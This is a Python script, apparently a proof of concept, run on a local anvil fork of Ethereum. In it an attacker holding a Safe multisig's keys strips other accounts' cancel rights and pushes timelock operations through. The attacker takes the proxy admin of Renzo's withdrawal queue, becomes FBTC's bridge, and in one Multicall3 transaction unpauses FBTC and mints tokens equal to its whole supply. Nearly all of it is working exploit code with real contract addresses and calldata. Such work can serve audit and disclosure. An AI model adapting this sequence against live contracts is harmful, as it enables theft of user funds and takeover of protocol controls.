# on a local anvil fork: an attacker with the Safe's keys takes the right to cancel from every other account before he orders anything
import subprocess,time,json,urllib.request,os
U=os.environ['FORK_URL']; P=8754; L=f'http://127.0.0.1:{P}'
CR='fd643c72710c63c0180259aba6b2d05451e3591a24e58b62239378085726f783'; A='00000000000000000000000000000000000a77ac'; ME='0x'+A
def rpc(m,p):
    r=json.load(urllib.request.urlopen(urllib.request.Request(L,json.dumps({'jsonrpc':'2.0','id':1,'method':m,'params':p}).encode(),{'content-type':'application/json'}),timeout=120)); return r['result'] if 'result' in r else {'err':r['error']}
def cast(*a): return subprocess.run(['cast',*a],capture_output=True,text=True,check=True).stdout.strip()
def tx(f,to,d):
    rpc('anvil_setBalance',[f,hex(10**19)]); rpc('anvil_impersonateAccount',[f])
    h=rpc('eth_sendTransaction',[{'from':f,'to':to,'data':d,'gas':hex(3000000)}])
    if isinstance(h,dict): return 'refused: '+str(h['err'].get('message'))[:110]
    for _ in range(600):
        r=rpc('eth_getTransactionReceipt',[h])
        if r: break
        time.sleep(.05)
    return 'done' if r['status']=='0x1' else 'refused: '+str(rpc('eth_call',[{'from':f,'to':to,'data':d},'latest']))[-130:]
call=lambda to,d:rpc('eth_call',[{'to':to,'data':d},'latest'])
def safe(S,need,owners,to,d,sender=None):
    'an order of the Safe: each owner approves the hash from his own account, which stands for a forged signature'
    n=int(call(S,'0xaffed0e0'),16); Z='0x'+'0'*40
    h=call(S,cast('calldata','getTransactionHash(address,uint256,bytes,uint8,uint256,uint256,uint256,address,address,uint256)',to,'0',d,'0','0','0','0',Z,Z,str(n)))
    os_=sorted(owners,key=lambda x:int(x,16))[:need]; sg=''
    for o in os_: tx(o,S,'0xd4d9bdcd'+h[2:]); sg+=o[2:].rjust(64,'0')+'0'*64+'01'
    return tx(sender or ME,S,cast('calldata','execTransaction(address,uint256,bytes,uint8,uint256,uint256,uint256,address,address,bytes)',to,'0',d,'0','0','0','0',Z,Z,'0x'+sg))
def own(S): return ['0x'+call(S,'0xa0e67e2b')[2:][128+64*i+24:128+64*i+64] for i in range(int(call(S,'0xa0e67e2b')[66:130],16))]
def fork(b):
    p=subprocess.Popen(['anvil','--fork-url',U,'--fork-block-number',str(b),'--port',str(P),'--silent','--no-rate-limit','--timeout','60000'])
    for _ in range(60):
        try: rpc('eth_blockNumber',[]); break
        except Exception: time.sleep(1)
    return p
def go(name,b,S,need,T,others,order,wait,run,cancel_id,after):
    p=fork(b)
    try:
        print('##',name); O=[o for o in own(S)]; EO=[o for o in O if len(rpc('eth_getCode',[o,'latest']))<=2 or rpc('eth_getCode',[o,'latest']).startswith('0xef0100')]
        for strike in (False,True):
            sn=rpc('evm_snapshot',[]); print(' ','the attacker strikes the cancellers off first' if strike else 'he orders without that')
            if strike:
                for w in others: print('    the Safe takes the right from',w,safe(S,need,EO,T,'0xd547741f'+CR+w[2:].rjust(64,'0')))
            for w in order: print('   ',w[0],safe(S,need,EO,w[1],w[2]))
            i=cancel_id()
            for w in others: print('    ',w,'cancels:',tx(w,T,'0xc4d252f5'+i[2:])); 
            rpc('evm_increaseTime',[wait+5]); rpc('evm_mine',[]); print('    after the wait the attacker runs it:',run(EO)); print('   ',after()); rpc('evm_revert',[sn])
    finally: p.terminate(); p.wait()
# Renzo: the timelock gives the proxy admin of the withdrawal queue to the attacker
S='0xd1e6626310fd54eceb5b9a51da2ec329d6d4b68a'; T='0x81f6e9914136da1a1d3b1efd14f7e0761c3d4cc7'; PA='0x91625601e2bbbeb7171c40c79fadbcfbff6a1982'; Z32='0x'+'0'*64
d='0xf2fde38b'+A.rjust(64,'0'); sch=cast('calldata','schedule(address,uint256,bytes,bytes32,bytes32,uint256)',PA,'0',d,Z32,Z32,'604800'); ex=cast('calldata','execute(address,uint256,bytes,bytes32,bytes32)',PA,'0',d,Z32,Z32)
go('Renzo, timelock 0x81f6e991, block 26,740,000, three keys',26740000,S,3,T,['0xadef586efb3287da4d7d1cbe15f12e0be69e0df0'],[('the Safe orders a new owner for the proxy admin of the withdrawal queue:',T,sch)],604800,
   lambda EO:safe(S,3,EO,T,ex),lambda:call(T,cast('calldata','hashOperation(address,uint256,bytes,bytes32,bytes32)',PA,'0',d,Z32,Z32)),lambda:'the proxy admin obeys 0x'+call(PA,'0x8da5cb5b')[-40:])
# FBTC: the guard's order names the attacker the bridge
S2='0xd5bc4bc0d8c055fcf2ba97010c9d32ffc7d424d9'; G='0x612c5267ac7c728092d564eb9d91e9ca4fdb3b21'; F='0xc96de26018a54d51c097160568752c4e3bd6c364'
d2='0x8dd14802'+A.rjust(64,'0'); s2=cast('calldata','scheduleSimple(address,uint256,bytes,uint8)',F,'0',d2,'0'); gr='0x2f2ff15dd8aa0f3194971a2a116679f7c2090f6939c8d4e01a2a8d7e41d55e5351469e63'+A.rjust(64,'0'); ZA='0x'+'0'*40
go('FBTC, guard 0x612c5267, block 26,738,500, five keys',26738500,S2,5,G,['0x2f44bd2a54ac3fb20cd7783cf94334069641dac9','0xe1952cae13501ab09ea95afd477be0d186c04f0e','0xea6321d38a501c684246ba7a2eb43b680ac34bc7','0xb578dc847e3142a366cf57b409c00fac6f38727d','0xbe73dea9c8dcddb6b03f7e5797b85982065fe34e'],
   [('the Safe lets the attacker send its orders:',G,gr),('the Safe schedules him as the bridge of FBTC:',G,s2)],259200,
   lambda EO:safe(S2,5,EO,F,d2),lambda:call(G,cast('calldata','hashOperation(address,uint256,bytes,uint8,uint256,uint256,uint256,address,address)',F,'0',d2,'0','0','0','0',ZA,ZA)),lambda:'the bridge of FBTC is 0x'+call(F,cast('calldata','bridge()'))[-40:])
# FBTC again: one of the accounts that may pause the token pauses it as well. The guard lets the Safe unpause without a wait, and the attacker does it all in one transaction, here through Multicall3, which stands for a contract of his
print('## FBTC, the same with a pause of the token')
p=fork(26738500)
try:
    M3='0xca11bde05977b3631167028862be2a173976ca11'; MOD='0x09e4c43ed89e5972df026d94fda3a7680637c59a'; ON=5; Z='0x'+'0'*40
    EO=[o for o in own(S2) if len(rpc('eth_getCode',[o,'latest']))<=2 or rpc('eth_getCode',[o,'latest']).startswith('0xef0100')]
    for w in ('0x2f44bd2a54ac3fb20cd7783cf94334069641dac9','0xe1952cae13501ab09ea95afd477be0d186c04f0e','0xea6321d38a501c684246ba7a2eb43b680ac34bc7','0xb578dc847e3142a366cf57b409c00fac6f38727d','0xbe73dea9c8dcddb6b03f7e5797b85982065fe34e'): print('    the Safe takes the right to cancel from',w,safe(S2,5,EO,G,'0xd547741f'+CR+w[2:].rjust(64,'0')))
    print('    the Safe lets his contract send its orders:',safe(S2,5,EO,G,'0x2f2ff15dd8aa0f3194971a2a116679f7c2090f6939c8d4e01a2a8d7e41d55e5351469e63'+M3[2:].rjust(64,'0')))
    un='0x3f4ba83a'; sb='0x8dd14802'+M3[2:].rjust(64,'0')
    print('    the guard lets an unpause of FBTC through without a wait:',bool(int(call(G,cast('calldata','isAllowedSelector(address,bytes4)',F,'0x3f4ba83a')),16)),', a new bridge:',bool(int(call(G,cast('calldata','isAllowedSelector(address,bytes4)',F,'0x8dd14802')),16)))
    for n,x in (('his contract as the bridge',sb),): print('    the Safe schedules',n+':',safe(S2,5,EO,G,cast('calldata','scheduleSimple(address,uint256,bytes,uint8)',F,'0',x,'0')))
    PR='0x120266ac9f9b2841e4815b5302f1de2be2f5c8d5'; rpc('evm_increaseTime',[259100]); rpc('evm_mine',[])
    print('    ',PR,'pauses FBTC through the module, just before the wait ends:',tx(PR,MOD,cast('calldata','pauseFBTC()')),'paused',int(call(F,cast('calldata','paused()')),16))
    rpc('evm_increaseTime',[200]); rpc('evm_mine',[])
    n=int(call(S2,'0xaffed0e0'),16); sup=int(call(F,'0x18160ddd'),16); cs=[]
    for j,x in enumerate((un,sb)):
        h=call(S2,cast('calldata','getTransactionHash(address,uint256,bytes,uint8,uint256,uint256,uint256,address,address,uint256)',F,'0',x,'0','0','0','0',Z,Z,str(n+j))); sg=''
        for o in sorted(EO,key=lambda y:int(y,16))[:5]: tx(o,S2,'0xd4d9bdcd'+h[2:]); sg+=o[2:].rjust(64,'0')+'0'*64+'01'
        cs.append((S2,cast('calldata','execTransaction(address,uint256,bytes,uint8,uint256,uint256,uint256,address,address,bytes)',F,'0',x,'0','0','0','0',Z,Z,'0x'+sg)))
    cs.append((F,cast('calldata','mint(address,uint256)',ME,str(sup))))
    print('    in one transaction he unpauses, becomes the bridge and mints:',tx(ME,M3,cast('calldata','aggregate((address,bytes)[])','['+','.join(f'({a},{b})' for a,b in cs)+']')))
    print('    supply before',sup/1e8,'after',int(call(F,'0x18160ddd'),16)/1e8,'the attacker holds',int(call(F,'0x70a08231'+A.rjust(64,'0')),16)/1e8)
finally: p.terminate(); p.wait()
